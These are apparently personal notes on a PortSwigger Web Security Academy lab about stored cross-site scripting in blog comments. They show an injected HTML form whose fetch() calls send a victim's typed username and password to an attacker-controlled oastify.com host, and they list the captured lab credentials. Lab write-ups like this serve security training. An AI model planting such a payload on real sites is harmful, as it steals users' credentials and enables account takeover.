---
title: "Password Capture via XSS | PortSwigger"
description: >-
  Password Capture via XSS notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Password Capture via XSS

### Exploiting Cross-site Scripting to Capture Passwords

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords" %}

This lab contains a persistent XSS vulnerability in the blog comment feature. A simulated user (victim) consults all comments after publication. The educational objective is to exploit this flaw to exfil the user name and password of the victim and then connect with these credentials.

A small form is injected into a comment. When the victim enters his/her information, `fetch()` requests send the values to a URL controlled by the attacker, allowing the user to capture the credentials.

Injected form

```html
User:
<input name="username" id="username"
onchange="fetch('https://oa2pwdff52rm383bb9abv5myepkh87ww.oastify.com?username=' + this.value)">
<br><br>

Password:
<input name="password" id="password" type="password"
onchange="fetch('https://oa2pwdff52rm383bb9abv5myepkh87ww.oastify.com?password=' + this.value)">
```

* The above form triggers the sending of `username` and `password` fields to the listening URL with each modification (`onchange`).

<figure><img src="../../.gitbook/assets/image (424).png" alt=""><figcaption></figcaption></figure>

Credentials captured:

* **User name:** `administrator`

<figure><img src="../../.gitbook/assets/image (425).png" alt=""><figcaption></figcaption></figure>

* **Password:** `qzkcz73zlwri7yiwpf31`

<figure><img src="../../.gitbook/assets/image (426).png" alt=""><figcaption></figcaption></figure>
